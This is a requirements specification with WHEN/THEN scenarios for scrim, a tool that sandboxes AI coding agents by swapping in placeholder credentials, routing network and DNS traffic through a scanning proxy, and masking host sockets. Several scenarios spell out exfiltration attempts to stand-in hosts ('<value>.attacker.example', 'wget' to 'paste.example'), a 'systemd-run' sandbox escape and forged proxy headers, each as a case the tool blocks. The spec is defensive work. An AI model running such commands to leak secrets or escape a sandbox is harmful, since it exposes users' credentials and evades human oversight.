#### Scenario: Launcher exports the OAuth token

- **WHEN** a launcher exports `CLAUDE_CODE_OAUTH_TOKEN`, scrim holds it as
  `proxy.credentials.anthropic-oauth`, and the user runs `scrim run -- claude`
- **THEN** Claude Code's `CLAUDE_CODE_OAUTH_TOKEN` is a placeholder starting with `sk-ant-oat01-`, the
  token is in no variable of its environment, and its requests reach the provider with the token

#### Scenario: Gemini CLI with the key held by scrim

- **WHEN** scrim holds `proxy.credentials.gemini-api-key`, the launcher exports `GEMINI_API_KEY` and
  sets `GEMINI_API_KEY_AUTH_MECHANISM=bearer`, and the user runs `scrim run -- gemini -p "..."`
- **THEN** Gemini CLI's `GEMINI_API_KEY` is the session's placeholder, `GEMINI_API_KEY_AUTH_MECHANISM`
  is not in its environment, and the provider receives the real key in `x-goog-api-key`

#### Scenario: OpenCode signed in

- **WHEN** scrim holds `proxy.credentials.anthropic-api-key` and OpenCode has a key from
  `opencode auth login`
- **THEN** OpenCode's inline configuration reads the anthropic key from `ANTHROPIC_API_KEY`, the
  placeholder, so its requests carry it instead of the stored key

### Requirement: Wrapper removes competing provider keys

For each provider credential the daemon holds, `scrim run` SHALL remove the inherited variables the
agent would send in place of the placeholder. A variable an `env:` reference of
`proxy.credentials.<kind>` names SHALL hold that kind's placeholder when the daemon holds the kind and
the session has a token, and SHALL be removed otherwise.

#### Scenario: API key and OAuth token both exported

- **WHEN** scrim holds `proxy.credentials.anthropic-oauth` and the user's environment sets
  `ANTHROPIC_API_KEY`
- **THEN** the agent's environment has no `ANTHROPIC_API_KEY`, so Claude Code sends the placeholder

#### Scenario: Launcher copies the key from the variable scrim reads

- **WHEN** `proxy.credentials.anthropic-oauth` is `env:MY_CLAUDE_TOKEN` and the agent's launcher
  runs `export CLAUDE_CODE_OAUTH_TOKEN="$MY_CLAUDE_TOKEN"` inside the session
- **THEN** `MY_CLAUDE_TOKEN` holds the session's placeholder, the launcher exports the placeholder,
  and the real token is in no variable of the session

### Requirement: Project-scoped agent hooks

scrim SHALL install its agent hooks for Claude Code into one project's personal settings file
instead of the user configuration when asked, recorded in a manifest of that project apart from the
user hooks, and the matching uninstall SHALL revert exactly that change. Status SHALL report the
hooks with the project directory. Other agents SHALL be refused.

#### Scenario: Hooks for one project

- **WHEN** the user installs the hooks for the project in the current directory
- **THEN** the project's Claude Code local settings hold scrim's hooks, the user's Claude Code
  configuration and the project's shared settings are unchanged, and status lists the hooks with the
  project directory

#### Scenario: Project hooks uninstalled

- **WHEN** the project hooks are uninstalled in that directory
- **THEN** scrim's handlers are removed, the project's other settings stay, and a file or directory
  install created is removed once nothing else is in it

#### Scenario: Agent without project hooks

- **WHEN** the project mode is asked for an agent other than Claude Code
- **THEN** install refuses and changes nothing

### Requirement: OpenCode serves self-hosted OpenAI-compatible routes

For each `openai-compatible` provider route, the OpenCode preset SHALL add an OpenCode provider of
the same name whose base URL is that route on scrim's LLM proxy, with the session header, SHALL
enable it (narrowed by a list the user set, as for the other providers) and SHALL accept a model of
that provider. It SHALL set only the base URL and the header, keeping the user's provider
definition.

#### Scenario: Launcher with a custom provider

- **WHEN** scrim has an `openai-compatible` route `taichi`, and a launcher runs OpenCode under
  `scrim run` with a file named by `OPENCODE_CONFIG` that defines provider `taichi` (npm package,
  models, base URL on the server) and `-m taichi/<model>`
- **THEN** OpenCode starts, keeps the provider's package and models, and sends its requests to
  scrim's `/taichi` route instead of the server

#### Scenario: No route of that name

- **WHEN** scrim has no route named `taichi` and the user runs `scrim run -- opencode run -m taichi/m`
- **THEN** `scrim run` refuses, naming the `openai-compatible` provider to configure

### Requirement: Session egress network

With `run.network: scrim`, and with `auto` (the default) on Linux where the namespace helper can
create a network namespace, `scrim run` SHALL start the agent in a network namespace whose only way
out is scrim: TCP to any address but scrim's listeners SHALL be redirected to a listener `scrim
run` serves, DNS to a resolver it serves, and other UDP and ICMP SHALL be refused.

#### Scenario: Client ignores the proxy variables

- **WHEN** a program in the session runs `curl --noproxy '*' https://api.example`
- **THEN** the connection reaches scrim's forward proxy, which intercepts it as `api.example` and
  scans it like a proxied request

#### Scenario: No user namespaces

- **WHEN** the host forbids unprivileged user namespaces and `run.network` is `auto`
- **THEN** the agent starts with `open` and the protections lines say that egress is not enforced

### Requirement: Session egress network fallback

If the namespace, its routes, its packet filter or a listener cannot be set up, `scrim run` SHALL
refuse to start the agent under `run.network: scrim`, and under `auto` SHALL start it with `open`
and say so in its protections lines. The packet filter SHALL be read back after it is installed
and before the routes are added, so a table the kernel did not keep counts as not set up and never
leaves the session with routes but no redirect.

#### Scenario: Packet filter refused

- **WHEN** the kernel refuses the nftables table and `run.network` is `scrim`
- **THEN** `scrim run` exits 125 naming the cause

#### Scenario: Packet filter dropped without an error

- **WHEN** the kernel aborts the nftables batch because a module it needs cannot be loaded, and the
  netlink library reports success, and `run.network` is `auto`
- **THEN** the agent starts with `open`, the protections line names the missing table and the
  modules it needs, and no connection from the session hangs

### Requirement: Redirected connections

`scrim run` SHALL hand each redirected connection to the forward proxy as a `CONNECT` to its
original destination with the session's credentials and `X-Scrim-Egress: redirected`. The forward
proxy SHALL honour the header only on a request that proves a session token, SHALL intercept TLS
by its server name and HTTP by its `Host`, scanning both like proxied requests, and SHALL treat
anything else as a connection it cannot read.

#### Scenario: Plain HTTP by address

- **WHEN** a program connects to `203.0.113.7:80` and sends `GET / HTTP/1.1` with `Host:
  example.test` carrying a watched value in the query
- **THEN** the request is decided as an egress of that value toward `example.test`

#### Scenario: Forged header

- **WHEN** a client without a session token sends `CONNECT` with `X-Scrim-Egress: redirected`
- **THEN** the header is ignored and the `CONNECT` is served as an ordinary one

### Requirement: Session DNS

`scrim run` SHALL resolve the session's DNS queries through the host's resolvers and SHALL answer
`REFUSED`, with an audit entry, a query whose name holds a watched value in a form the data plane
guard reads. If the check cannot be made, the query SHALL be refused.

#### Scenario: Value in a name

- **WHEN** a program looks up `<value>.attacker.example`
- **THEN** the lookup fails and no resolver outside the session receives the name

### Requirement: Connections scrim cannot read

A redirected connection that is neither TLS scrim can intercept nor HTTP SHALL be relayed when its
address is private (RFC 1918, `100.64.0.0/10`, link-local, `fc00::/7`), and decided as
`egress.raw` toward any other address, this host's loopback included (change
`session-network-loopback`). After a client refused scrim's certificate for a host, later
redirected TLS connections to it SHALL be treated as unreadable.

#### Scenario: Local database

- **WHEN** a program in the session runs `psql` against `localhost:5432`, where a database published
  by a container outside the session listens
- **THEN** an `egress.raw` approval names `connection://localhost:5432` once, and with "Always" later
  connections to that port go through without asking

#### Scenario: Database on the LAN

- **WHEN** a program in the session runs `psql` against `10.0.0.5:5432`
- **THEN** the connection reaches it without an ask

#### Scenario: ssh to a forge

- **WHEN** `git push` over ssh connects to `github.com:22` for the first time
- **THEN** an `egress.raw` approval names `github.com:22`, and with "Always" later connections there
  go through without asking

#### Scenario: Server in the session

- **WHEN** the agent starts a server on port 3000 in the session and a test in the session fetches
  `http://localhost:3000`
- **THEN** the test reaches the server in the session, not the host

### Requirement: Session cannot start processes outside it

In the `scrim` and `proxy-only` networks `scrim run` SHALL mask, for the agent, the Unix sockets
through which a process can have commands run or connections opened outside the session (the
session bus, the systemd user manager, container engines, terminal multiplexers, editor servers,
ssh control sockets, agent sockets other than scrim's, the host's resolvers and display servers).
The protections lines SHALL name what stays open.

#### Scenario: systemd-run

- **WHEN** a program in the session runs `systemd-run --user sh -c 'curl ...'`
- **THEN** it fails to reach the user manager and nothing runs outside the session

### Requirement: Rootless podman in the session

In the `scrim` network, when the user has subordinate ID ranges, `scrim run` SHALL map them into the
session's user namespace and SHALL let rootless podman run in the session, with a store of the
session and its connections redirected to scrim like any other. Without ranges the protections
lines SHALL say that podman is unavailable in the session.

#### Scenario: Session store removed

- **WHEN** a session that pulled an image and ran a container ends
- **THEN** the session's containers, images and storage are removed

#### Scenario: Container sends a value

- **WHEN** a program in the session runs `podman run --rm alpine wget -O- http://paste.example/?v=<value>`
- **THEN** the container starts and its request is decided as an egress of that value

#### Scenario: HTTPS from a container

- **WHEN** a container started in the session fetches `https://api.example` with a client that reads
  the system trust bundle
- **THEN** it trusts scrim's certificate through the session bundle mounted in the container, and the
  request is scanned

#### Scenario: Remote podman

- **WHEN** a program in the session runs `podman --remote ps`
- **THEN** it fails: the user's podman socket is masked

### Requirement: Nothing written into the agent's terminal while it runs

`scrim run` SHALL write nothing to its standard error between starting the agent and the agent's
exit. Its notices, warnings and log lines produced in that window SHALL be held, up to a bound, and
written after the agent exits, with a count of what the bound dropped. The agent's own streams SHALL
be passed through unchanged.

#### Scenario: Project file changes while the agent runs

- **WHEN** a project file changes while the agent runs and `scrim run` has a warning about it
- **THEN** the warning is written after the agent exits, not while it runs

#### Scenario: Full-screen agent

- **WHEN** the agent and `scrim run` share one terminal and the agent marks its start and end on it
- **THEN** no line of `scrim run`'s appears between the two marks

### Requirement: Session loopback

In the `scrim` network, connections to loopback addresses (`127.0.0.0/8`, `::1`) SHALL stay in the
session's network namespace: they SHALL NOT be redirected to scrim, a server a program of the
session listens on SHALL be reached directly on the address and family it listens on, and a
loopback port that neither the session nor the host listens on SHALL refuse the connection. DNS
queries to any address, loopback included, SHALL still go to scrim's resolver.

#### Scenario: Dev server on IPv4 only

- **WHEN** a program in the session listens on `127.0.0.1:8000` and another runs
  `curl http://localhost:8000`
- **THEN** curl reaches the server, falling back from `::1` to `127.0.0.1` as it does outside a
  session

#### Scenario: Closed port

- **WHEN** a program in the session connects to a loopback port nothing in the session listens on
- **THEN** the connection is refused at once

#### Scenario: Hung server

- **WHEN** a server in the session accepts no connections and another server in the session is
  fetched
- **THEN** the second fetch is answered without waiting for the first

### Requirement: Host loopback services are asked about per port

In the `scrim` network, a connection to a loopback port the host listens on and no socket of the
session serves SHALL reach scrim with its destination unchanged and SHALL be decided as
`egress.raw` with the reference `connection://localhost:<port>`, for either address family; an
"Always" answer SHALL leave a grant on that reference. A redirected connection to a loopback or
unspecified address SHALL never be relayed without a decision, whatever name the client gives it.

#### Scenario: Host database, asked once

- **WHEN** a program in the session connects to `127.0.0.1:5432`, where a database outside the
  session listens, and the approval is answered "Always"
- **THEN** the connection reaches the database, and a later session connects to it without asking

#### Scenario: Port closed on the host too

- **WHEN** a program in the session connects to a loopback port neither the session nor the host
  listens on
- **THEN** the connection is refused at once and nothing is asked

#### Scenario: Session server on a port the host uses

- **WHEN** the host listens on `127.0.0.1:3000` and a server in the session listens on the same port
- **THEN** a program in the session reaches the session's server, without asking

#### Scenario: Forged name

- **WHEN** a client holding the session's proxy credentials sends `CONNECT 127.0.0.1:22` with
  `X-Scrim-Egress: redirected` and `X-Scrim-Egress-Name: github.com`
- **THEN** the connection is decided as `connection://localhost:22`, and no grant for `github.com`
  applies

### Requirement: Session IPv6

In the `scrim` network, the session SHALL get an IPv6 default route only when the host has an IPv6
route to the internet; without it an IPv6 connection out of the session SHALL fail at once with
"network unreachable". When a redirected connection scrim cannot read is to an IPv6 address the
host cannot connect to, and the session's DNS named that address, scrim SHALL try the name's IPv4
addresses of the same kind (public or private), never a loopback or unspecified one.

#### Scenario: Host without IPv6

- **WHEN** the host has no IPv6 route to the internet and `ssh -6 git@gitlab.com` runs in the
  session
- **THEN** ssh fails at once with "Network is unreachable", and plain `ssh` connects over IPv4

### Requirement: Session temporary directory

A session in namespaces of its own (the namespace view or a `scrim` or `proxy-only` network) SHALL
get `TMPDIR` pointing at a directory of the session, under `$XDG_CACHE_HOME/scrim/sessions/<id>`,
removed when the session ends, unless `XDG_RUNTIME_DIR` is unset (scrim's runtime directory then
lives under the temporary directory, and `TMPDIR` is left as it is).

#### Scenario: Daemon started in the session

- **WHEN** a program in the session starts `gopls -remote=auto`
- **THEN** its daemon's socket is in the session's temporary directory, and `gopls` outside the
  session does not connect to it

### Requirement: Session cache sweep

`scrim run` SHALL hold a lock on the session's cache directory while the session runs, and SHALL
remove, when a session starts, the cache directories of sessions whose lock nobody holds, and those
without a lock file once they are a day old, including podman stores whose files belong to
subordinate IDs.

#### Scenario: scrim run was killed

- **WHEN** `scrim run` was killed with `SIGKILL` while its session's podman store held images, and
  a new session starts
- **THEN** the old session's cache directory is removed

### Requirement: Session network failures are logged

A connection out of the session that scrim could not carry (no original destination, the forward
proxy unreachable or refusing it, a raw connection that cannot connect) SHALL be logged at warning
level with its destination, by `scrim run` to `run-daemon.log` in scrim's state directory, never to
the agent's terminal.

#### Scenario: Forward proxy gone

- **WHEN** scrim's forward proxy stops while a session runs and a program connects out
- **THEN** `run-daemon.log` has a warning naming the destination

### Requirement: Keeper answers belong to their request

Every request `scrim run` sends to the session's keeper SHALL carry an ID that the keeper's answer
repeats, and `scrim run` SHALL drop answers to earlier requests, so an answer that arrives after its
request timed out is never taken for a later request's.

#### Scenario: Late answer

- **WHEN** a re-cover request times out, its answer arrives later, and the next re-cover fails
- **THEN** the failure is reported, not the late answer's success

### Requirement: Session DNS names last for the session

`scrim run` SHALL name a redirected connection by the name the session's DNS last gave its address
for as long as the session lives, whatever the DNS answer's TTL, and SHALL replace an address's
name when a newer answer gives it another. The memory SHALL be bounded, forgetting the address used
least recently first.

#### Scenario: Pooled connection hours after the lookup

- **WHEN** a program in the session resolved `github.com` and opens a connection to the address it
  got hours later
- **THEN** the connection is decided by the name `github.com`, so a grant on
  `connection://github.com:22` matches it and an approval names the host, not the address

### Requirement: Wrapper daemon outlives the run that started it

When no scrim daemon answers, `scrim run` SHALL start one as a process of its own, detached from the
terminal and from every session's process tree. That daemon SHALL keep running while any `scrim run`
session of the user is open and SHALL exit `run.daemon-idle-timeout` after the last one ended.
Concurrent runs SHALL start at most one daemon between them. The daemon SHALL read the user/global
configuration only.

#### Scenario: Run in a repository with its own configuration

- **WHEN** no daemon runs and `scrim run` starts in a repository with a `.scrim.yaml`
- **THEN** the daemon it starts gets neither `--config` nor `SCRIM_CONFIG` and reads the user's
  configuration
- **AND** the session gets the repository's configuration at mint

#### Scenario: First run exits while a second session works

- **WHEN** no daemon runs, a user starts `scrim run -- claude` in one terminal and another
  `scrim run -- claude` in a second, and the first agent exits
- **THEN** the first `scrim run` returns to the shell at once
- **AND** the second session's next model request and tool request still go through scrim

#### Scenario: Last session ends

- **WHEN** the last `scrim run` session using a daemon that `scrim run` started has ended
- **THEN** the daemon exits after `run.daemon-idle-timeout`, and the next `scrim run` starts the
  installed version

#### Scenario: Data plane slow to start

- **WHEN** `scrim run` starts a daemon whose data plane takes longer than
  `run.daemon-idle-timeout` to become ready
- **THEN** the daemon does not exit before its data plane is ready, and the idle timeout counts
  from then

#### Scenario: scrim proxy started after a session

- **WHEN** a user starts `scrim proxy` while the daemon a `scrim run` started has no session left
- **THEN** that daemon stops and has exited before `scrim proxy` opens the state and takes its
  listeners; while it still serves a session, `scrim proxy` refuses and says so
- **AND** a `scrim run` started meanwhile starts no other daemon and uses the one `scrim proxy`
  starts
- **AND** a background daemon that is still exiting when `scrim proxy` starts is waited for before
  `scrim proxy` opens the state

#### Scenario: Run finds a daemon starting or stopping

- **WHEN** `scrim run` finds a daemon that is not ready yet, or one that stops before the run has
  read its CA certificate
- **THEN** the run waits for the starting one to be ready, and uses or starts the next daemon in
  place of the stopping one once it has exited, without failing on either

#### Scenario: Two runs start together

- **WHEN** two `scrim run` start at the same moment with no daemon running
- **THEN** one daemon starts and both sessions use it

### Requirement: Wrapper says which daemon version serves it

When the daemon a `scrim run` uses reports another version than the `scrim` binary, `scrim run`
SHALL print one line before the agent starts naming both versions and when the new version takes
over: once every session using the daemon has ended, for a daemon `scrim run` started; after a
restart, for one run by `scrim proxy` or a service.

#### Scenario: Patch upgrade while a session runs

- **WHEN** scrim is upgraded from 3.0.1 to 3.0.2 while a `scrim run` session uses a daemon that
  `scrim run` started, and the user starts another `scrim run`
- **THEN** before the agent starts it prints that the daemon runs 3.0.1, this scrim is 3.0.2, and
  3.0.2 takes over once every session using that daemon has ended

### Requirement: Session reports a daemon that stops answering

While the agent runs, `scrim run` SHALL check the daemon serving its session and SHALL record when
it stops answering or stops being ready, and when it is back. It SHALL say so, with the time, among
its lines held until the agent exits; it SHALL NOT write into the agent's terminal while it runs.

#### Scenario: Daemon killed during a session

- **WHEN** the daemon serving a `scrim run` session is killed while the agent runs
- **THEN** nothing is written into the agent's terminal while it runs
- **AND** after the agent exits `scrim run` prints a warning saying when the daemon stopped
  answering and that the agent's model and tool requests failed until it was back

### Requirement: A session is known to the data plane before its agent starts

The daemon SHALL answer a session mint only after the data plane has applied a snapshot that lists
the session, whether or not the session has project values or a repository configuration. If the
data plane does not take the snapshot, the daemon SHALL end the session and fail the mint.

#### Scenario: First connection of a session without project values

- **WHEN** a `scrim run` session with no project values and no repository configuration opens a
  raw connection to `203.0.113.10:22` as its first action
- **THEN** an `egress.raw` approval names `connection://203.0.113.10:22`, and a denied connection
  is closed without any bytes reaching the program

### Requirement: Unproven redirected connections are refused

The forward proxy SHALL refuse a `CONNECT` marked `X-Scrim-Egress: redirected` that does not prove
a live session listed in the data plane's snapshot, with 403 `egress_denied`, a warning in the data
plane's log and an audit entry. It SHALL NOT serve such a connection as an ordinary `CONNECT`.

#### Scenario: Session the data plane does not list

- **WHEN** a redirected `CONNECT` to `203.0.113.10:22` carries a session token the snapshot does
  not list
- **THEN** the `CONNECT` is answered 403, nothing is relayed, no TLS is attempted, and no
  `egress.raw` decision is asked

### Requirement: Claude Code base URLs pinned

`scrim run` SHALL pass Claude Code a session-only `--settings` file whose `env` repeats scrim's base
URLs, so that a launcher script or the user's own settings cannot replace them. When the command
passes its own `--settings`, `scrim run` SHALL warn that its `env` may send prompts around scrim.

#### Scenario: Launcher replaces the base URL

- **WHEN** a user runs `scrim run --agent claude -- my-launcher` and the launcher exports its own
  `ANTHROPIC_BASE_URL` before it starts `claude "$@"`, or `~/.claude/settings.json` sets one in `env`
- **THEN** Claude Code still sends its requests to scrim's LLM proxy

#### Scenario: Command passes its own settings

- **WHEN** a user runs `scrim run -- claude --settings my-settings.json`
- **THEN** `scrim run` warns that Claude Code may take that file's `env` over scrim's

### Requirement: Connections that cannot be intercepted are relayed after a decision

For a client that proves a `scrim run` session, a `CONNECT` tunnel that cannot be intercepted
SHALL be decided as `egress.raw` toward `connection://host:port` before the `CONNECT` is answered,
and relayed byte for byte when allowed. Toward addresses that are all private and not loopback it
SHALL be relayed without a decision. A denial SHALL answer the `CONNECT` with 403 `egress_denied`.
A host scrim routes and any `CONNECT` from a client without a session SHALL be intercepted.

#### Scenario: kubectl with a client certificate

- **WHEN** `kubectl` in a session connects through the forward proxy to an API server whose
  certificate is issued by the cluster's own CA and which asks for the client certificate of the
  kubeconfig, and the `egress.raw` decision allows it
- **THEN** the tunnel is relayed, `kubectl` verifies the server against its own CA, the server
  receives the client certificate, and the request succeeds

#### Scenario: Denied relay

- **WHEN** the `egress.raw` decision for such a tunnel is denied
- **THEN** the `CONNECT` receives 403 with `x-scrim-error: egress_denied` and nothing reaches the
  server

#### Scenario: Pinned client

- **WHEN** a client refused scrim's certificate for a host whose certificate scrim trusts
- **THEN** its next tunnel to that host is decided and relayed

#### Scenario: Bound host

- **WHEN** a credential binding names a host whose certificate scrim does not trust
- **THEN** tunnels to it are intercepted, never relayed

### Requirement: Which tunnels cannot be intercepted

A tunnel SHALL count as one that cannot be intercepted when the client refused scrim's certificate
for that `host:port` before, or when a TLS probe by scrim finds that scrim does not trust the
server's certificate or that the server asks for a client certificate. Probe findings SHALL be
cached by `host:port` for at most 10 minutes.

#### Scenario: Probe of a cluster API server

- **WHEN** a session's client opens a tunnel to a server whose certificate chains to a CA scrim
  does not trust
- **THEN** the tunnel is decided and relayed, and a second tunnel within 10 minutes does not probe
  again

### Requirement: Session browser trust store

With the namespace view or the home mirror, `scrim run` SHALL show the session its own NSS
database at `~/.pki/nssdb`, created in the session directory with `certutil` and trusting scrim's
CA: mounted only over an existing directory, or linked from the mirror. The user's database SHALL
NOT be written or created. When it cannot be done and a browser MCP server is configured or the
user's database exists, `scrim run` SHALL warn and say why.

#### Scenario: Headless Chromium

- **WHEN** headless Chromium in a session loads an HTTPS page through scrim's forward proxy
- **THEN** it accepts scrim's certificate and the user's `~/.pki/nssdb` is unchanged after the
  session

#### Scenario: No certutil

- **WHEN** `certutil` is not installed and `~/.pki/nssdb` exists
- **THEN** `scrim run` warns that browsers in the session do not trust scrim's CA and names the
  package

### Requirement: Browser MCP servers in a session without a display

In the `scrim` and `proxy-only` networks the display servers SHALL stay masked. When the project's
`.mcp.json` or the user's Claude Code configuration declares an MCP server that drives a browser
(by its name, command or arguments: Playwright, chrome-devtools, Puppeteer) and scrim does not
broker it, `scrim run` SHALL warn before the agent starts that the session has no display and say
to run the server headless or declare it under `mcp.servers` with `display: true`.

#### Scenario: Playwright MCP in .mcp.json

- **WHEN** the project's `.mcp.json` runs `@playwright/mcp` and the session uses the `scrim` network
- **THEN** the pre-start warnings name the server and suggest `--headless` or a brokered server
  with `display: true`
